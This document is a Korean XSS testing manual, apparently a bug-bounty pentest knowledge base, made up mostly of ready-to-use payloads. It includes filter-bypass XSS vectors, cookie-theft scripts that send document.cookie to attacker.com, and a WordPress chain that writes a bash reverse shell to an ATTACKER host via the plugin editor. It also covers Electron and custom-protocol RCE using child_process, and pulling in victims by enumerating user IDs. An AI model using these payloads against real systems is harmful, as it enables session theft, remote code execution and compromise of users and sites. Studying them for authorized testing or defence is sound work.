> 짧은 표의 「XSS → RCE」「사용자 정의 프로토콜 → RCE」는 제목으로 검색하세요. 영문 부록 / polyglot 백과는 제거했습니다. 마이너 이벤트와 권한 컨텍스트는 여전히 남겨 두었습니다.
> **아래 payload들은 가속용일 뿐 체크리스트가 아닙니다.** 현장에서 컨텍스트에 맞게 직접 고르고 직접 변형하세요. 표에 없는 인코딩/이벤트/태그도 그대로 시도해야 합니다. 이 절에서 다룬 몇 가지 것만 반복 테스트하는 것은 금지합니다.

## 1. 기존 지식 베이스

# XSS 테스트 매뉴얼

## XSS 유형 판단

| 유형 | 특징 |
|------|------|
| 저장형 | payload가 데이터베이스에 저장되어 다른 사람이 접근할 때 실행됨 |
| 반사형 | payload가 URL 파라미터에 있으며 클릭을 유도해야 함 |
| DOM형 | 순수 프런트엔드에서 처리되며 서버를 거치지 않음 |

뚫렸다면 `vuln-report-format`에 따라 등급을 정하고, 저장형/반사형/DOM형으로 등급을 올리지 않는다.

---

## 일반적인 주입 지점

```
검색창 → 검색 결과 페이지
댓글/메시지 영역
프로필(닉네임, 서명, 소개)
파일명(업로드 후 표시)
404/오류 페이지(URL 파라미터 표시)
알림 메시지 내용
고객 상담 채팅
리치 텍스트 편집기
Git / 문서 사이트의 README, Wiki, 이슈, MR 설명(웹과 데스크톱 클라이언트 모두 테스트, §8 XSS→RCE 참고)
데스크톱 클라이언트 사용자 지정 프로토콜(scheme 매개변수에 url / open / openUrl / webview 포함, §8 사용자 지정 프로토콜→RCE 참고)
리다이렉트 매개변수 backUrl / returnUrl / redirect / next(javascript: 또는 javascript%3A + document.write(document.cookie))
리치 텍스트 / BBCode / wiki(`[p]` `[[p]]` `[div]`를 HTML로 변환할 때 속성이 함께 따라붙음; 페이지에 Layui/animate.css가 있으면 기존 애니메이션 class + onanimationstart를 붙임)
```

---

## 기본 Payload

```html
<!-- 기본 검증 -->
<script>alert(1)</script>
<script>alert(document.domain)</script>

<!-- script 태그 없음 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>

<!-- 속성 주입(속성 닫기) -->
" onmouseover="alert(1)
' onmouseover='alert(1)
"><img src=x onerror=alert(1)>
```

---

## WAF 우회 Payload

```html
<!-- 대소문자 -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=X ONERROR=alert(1)>

<!-- 이벤트 다양화 -->
<body onpageshow=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- 비주류 자동 이벤트: onerror/onload가 제거될 때 사용. 알 수 없는 태그에도 연결 가능. 인라인 스코프에서 cookie는 document.cookie임 -->
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<!-- 알 수 없는 태그가 제거되면 input으로 교체; content-visibility:auto만 있으면 되고 display:block은 필요 없음 -->
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
<!-- Popover: style이 제거되면 이 항목으로 교체. 버튼을 한 번 눌러야 함. 인라인 URL은 document.URL임 -->
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>

<!-- 인코딩 -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<a href="javascript:\u0061lert(1)">click</a>

<!-- 주석 분할 -->
<scr<!--주석-->ipt>alert(1)</scr<!--주석-->ipt>

<!-- 백틱 사용 -->
<img src=`x` onerror=alert(1)>
```

---

## Cookie 탈취 Payload

```html
<!-- Cookie를 공격자 서버로 전송 -->
<script>
new Image().src="https://attacker.com/steal?c="+encodeURIComponent(document.cookie)
</script>

<!-- fetch 버전(더 신뢰할 수 있음) -->
<script>
fetch("https://attacker.com/steal",{method:"POST",body:document.cookie})
</script>

<!-- SRC 검증(실제 수신 불필요, dnslog 사용 가능) -->
<script>
document.write('<img src="http://'+document.cookie.split(';')[0].split('=')[1]+'.your-dnslog.cn">')
</script>
```

---

## DOM XSS 찾기

```javascript
// 위험한 수신 지점 찾기
search_in_sources("innerHTML")
search_in_sources("document.write")
search_in_sources("eval(")
search_in_sources("location.hash")
search_in_sources("location.search")

// 일반적인 DOM XSS 소스
document.location.hash    // # 뒤의 내용
document.location.search  // ? 뒤의 매개변수
document.referrer
window.name
postMessage
```

---

## XSS 증명 방식(SRC 요구 사항)

SRC 제출 시 **alert(1) 사용은 금지**되며, 위험을 증명하려면 다음을 사용해야 합니다:

```javascript
// Cookie를 읽을 수 있음을 증명
alert(document.cookie)
// 인라인 이벤트에서는 a=alert,a(cookie) 또는 a=alert,a(URL)로 작성할 수 있음(스코프는 document.cookie / document.URL)

// token(localStorage)을 읽을 수 있음을 증명
alert(localStorage.getItem('token') || sessionStorage.getItem('token'))

// domain 증명(self-xss가 아님을 증명)
alert(document.domain)
```

---

### 비주류 이벤트 + 인라인 스코프(onerror/onload가 차단될 때)

태그 이름은 자유롭게(`c2xh` / `c2xl` 같은 알 수 없는 요소에도 붙일 수 있음) 사용할 수 있습니다. 인라인 이벤트의 스코프에서는 `document`에 접근할 수 있습니다: `cookie` = `document.cookie`, `URL` = `document.URL`. `document` / `alert(1)`이 차단될 때는 `a=alert,a(cookie)` 또는 `a=alert,a(URL)`을 사용하세요.

점 없이(`style`이 남아 있을 때):

```html
<c2xh oncontentvisibilityautostatechange=a=alert,a(cookie) style=display:block;content-visibility:auto>
<input style=content-visibility:auto oncontentvisibilityautostatechange="alert(1)">
```

알 수 없는 태그가 제거되면 `input` / `p`(또는 다른 화이트리스트 태그)로 바꿔라. `input`에는 보통 `content-visibility:auto`만 있으면 되고, `display:block`을 다시 쓸 필요는 없다. `alert(1)`이 통과되면 먼저 통과시키고; 막히면 `a=alert,a(cookie)`로 바꿔라.

리치 텍스트 / BBCode / wiki가 `[p]`, `[[p]]`, `[div]`를 해당 HTML로 변환하면서 속성을 그대로 전달한다면, 허용된 태그에 바로 붙여라:

```
[[p oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto][/p]]
[div onmousemove=eval.call`${'al\x65rt(1)'}` style=position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999][/div]
```

`onmousemove`는 마우스를 가리키거나 움직여야 한다; `position:fixed`로 화면을 가득 채우는 것은 마우스가 움직이면 바로 걸리게 하기 위해서다. `eval.call\`...\``는 태그 템플릿으로 `eval`을 호출하는 것이다; `\x65`는 `e`라서 리터럴 `alert`를 피한다. 자동 이벤트가 통과되면 이 방법은 쓰지 마라.

`onerror`/`onload`가 제거되고 자동 이벤트도 동작하지 않을 때는 포인터 이벤트로 바꾸고 + 요소를 크게 늘려라; 마우스가 들어오면 바로 걸린다(URL 인코딩이 흔함):

```
<svg%20id%3dmySvg%20onpointerenter%3da=alert,a(cookie)%20width%3d10000%20height%3d10000></svg>%2F%2F
```

디코딩하면 `<svg id=mySvg onpointerenter=a=alert,a(cookie) width=10000 height=10000></svg>//`이다. 끝의 `//`는 주입 지점 뒤의 잔여물을 주석 처리한다. 가짜 트리거: 이 매우 큰 svg 안으로 들어가지 않음; 태그/이벤트가 제거됨.

페이지에 이미 Layui / animate.css 같은 기성 애니메이션이 포함되어 있으면, 라이브러리의 class를 붙이고 `onanimationstart`로 자동 발동시켜라; 직접 `@keyframes`를 작성할 필요는 없다:

```
[div class=layui-anim-up onanimationstart=javascript:alert(1)][/div]
```

이벤트 핸들러에 `javascript:alert(1)`을 쓸 때, `javascript:`는 JS 레이블(label)이고 뒤의 `alert(1)`은 그대로 실행되며, URL 프로토콜이 아니다. 오탐: 페이지에 이 CSS가 없음; class / 이벤트가 제거됨; 애니메이션이 재생되지 않음.

오탐: 태그 이름만 바꿈, 속성이 제거됨; 변환 결과가 순수 텍스트임; 마우스를 움직이지 않음; `style`이 제거되어 작은 조각만 남아 정확히 호버해야 함; CSP가 `eval`을 금지함. 앞의 「Life：face」 같은 것은 본문일 뿐 payload의 일부가 아니다.

`style` / `content-visibility`가 제거되면 Popover로 바꾸고, 버튼을 한 번 눌러야 한다. `popovertarget`이 `id`와 맞고, `onbeforetoggle`은 팝업 전에 발동한다:

```html
<button popovertarget=x>Click me</button><c2xl onbeforetoggle=a=alert,a(URL) popover id=x>Go</c2xl>
```

Chrome / Edge 우선. Firefox, Safari에서는 이 두 API가 자주 동작하지 않으니 다른 이벤트로 바꾸면 되고, 이 항목이 죽은 것은 아니다. Popover 항목은 버튼을 누르지 않았다면 뚫린 것으로 치지 않는다.

## 8. XSS → RCE / 사용자 정의 프로토콜 (짧은 표에 포인터 있음)

### XSS → RCE (특권 컨텍스트, 위의 Cookie 탈취와 같은 체인의 업그레이드)

저장형/반사형 XSS를 뚫은 뒤, 또는 Electron이 외부 사이트 페이지를 스스로 특권 창으로 끌어온 뒤에 묻는 것은: **이 JS가 누구의 프로세스에서 실행되는가**이다. 웹페이지 안에서는 그저 세션일 뿐이고, 플러그인을 작성하거나 로컬 브리지를 호출할 수 있는 곳에 도달해야 RCE다. 아래 몇 가지는 같은 범주이며, 상호 배타적이지 않다.

**웹 백오피스(WordPress 등)**: 관리자 세션 + 플러그인/테마를 수정할 수 있는 편집기. Hello Dolly는 그저 기존 파일일 뿐이며, 다른 쓰기 가능한 진입점도 똑같이 공략한다.

```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?=`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`;?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

**데스크톱 클라이언트(CEF / Electron / 기업 Git GUI)**: node 브리지 / `nodeIntegration` / `enableRemoteModule` / 노출된 `Buffer`·`require`·`child_process`가 있으면, 페이지 안의 JS가 로컬 프로세스에서 실행된다. payload는 현장에 맞게 선택하라(자동 리다이렉트, 외부 링크, 이벤트, 원격 페이지), **어떤 한 가지 gadget을 그대로 베끼지 마라**. 샌드박스가 죽었으면 → 일반 저장형 XSS로 계속 웹페이지를 공략하고, 이 항목이 죽었다고 선언하지 마라.

전달 1(저장형 XSS): README, 이슈, 댓글에 저장된 HTML을 클라이언트가 웹페이지처럼 렌더링한다. 구성원/초대 API가 숫자 `user_id`만 받으면, 숫자를 증가시키며 사람을 끌어오면 된다(즉 `idor-test.md`에 이미 있는 순차 ID + 대량 쓰기). 상대의 클론 목록이 격리되지 않으면, 당신의 저장소가 그의 클라이언트에 나타나고 README를 열면 트리거된다. 사람을 끌어오는 것 자체는 취약점의 본체가 아니며, 본체는 여전히 클라이언트가 HTML을 특권 XSS로 렌더링하는 것이다.

### 사용자 정의 프로토콜 → RCE(짧은 표에 포인터가 있음)

전달 2(사용자 정의 프로토콜, 저장형 XSS가 먼저 있을 필요는 없음): 클라이언트가 자체 scheme을 등록했다. macOS에서는 `Info.plist`의 `CFBundleURLSchemes`를 보고, Windows에서는 설치 시 기록되는 프로토콜을 보며, 패키지 안의 JS에서 `setAsDefaultProtocolClient` / `open-url` / `second-instance`를 검색한다. 프로토콜 파라미터에 `url`, `urlType`, `open`, `openUrl`, `webview`가 나타나면 외부 사이트 주소를 밀어 넣어 본다. 두 가지 흔한 형태(필드명은 현장에 맞추고, 그대로 베끼지 마라):

- JSON：`scheme://app/open?params={"url":"http://attacker","urlType":1}`
- 플랫: `scheme://openUrl?url=http://attacker/exp.html`

브라우저 주소 표시줄이나 임의의 `href`로 열면 시스템이 「이 앱을 열까요?」라고 묻습니다 — 상대방이 한 번 클릭하면 합리적인 상호작용으로 간주되며, 중간자가 필요하지 않습니다.

공격 페이지는 먼저 브리지를 탐색한 뒤 계산기를 띄웁니다. Electron 18+이거나 `remote`가 없다고 해서 멈추지 마세요. 순서: `typeof process` → `typeof require`(`require.toString()`에 `native`가 포함되어야 진짜로 간주) → `window.require` → 없으면 프리로드 브리지 / `window.electron.ipcRenderer`를 확인합니다. `require`로 `child_process`를 직접 쓸 수 있으면 그것을 사용하고, 오래된 창에서만 다음을 사용합니다:

```
const {remote} = require('electron');
remote.require('child_process').exec('open -a Calculator');
```

Windows에서는 명령을 `calc`로 바꿉니다. 프리로드가 `ipcRenderer`만 노출하고 명령을 호출할 수 없다 → 이 브리지는 뚫리지 않았으므로 RCE로 쓰지 마세요.

성공으로 계산: 로컬에서 계산기가 뜨거나 지정한 무해한 명령이 실행됨. 브라우저 alert만 뜨거나, 클라이언트가 렌더링하지 않거나, 「앱 열기」만 뜨고 외부 사이트를 로드하지 않거나, 이동했지만 실행되지 않음 → 호출/저장형 XSS에 머물고 RCE로 쓰지 마세요. 프로토콜이 자사 도메인만 열고 `require`와 `remote`가 모두 없음 → 이 전달은 여기까지이며, 전달 1이나 웹 페이지로 바꿔 공격하세요.
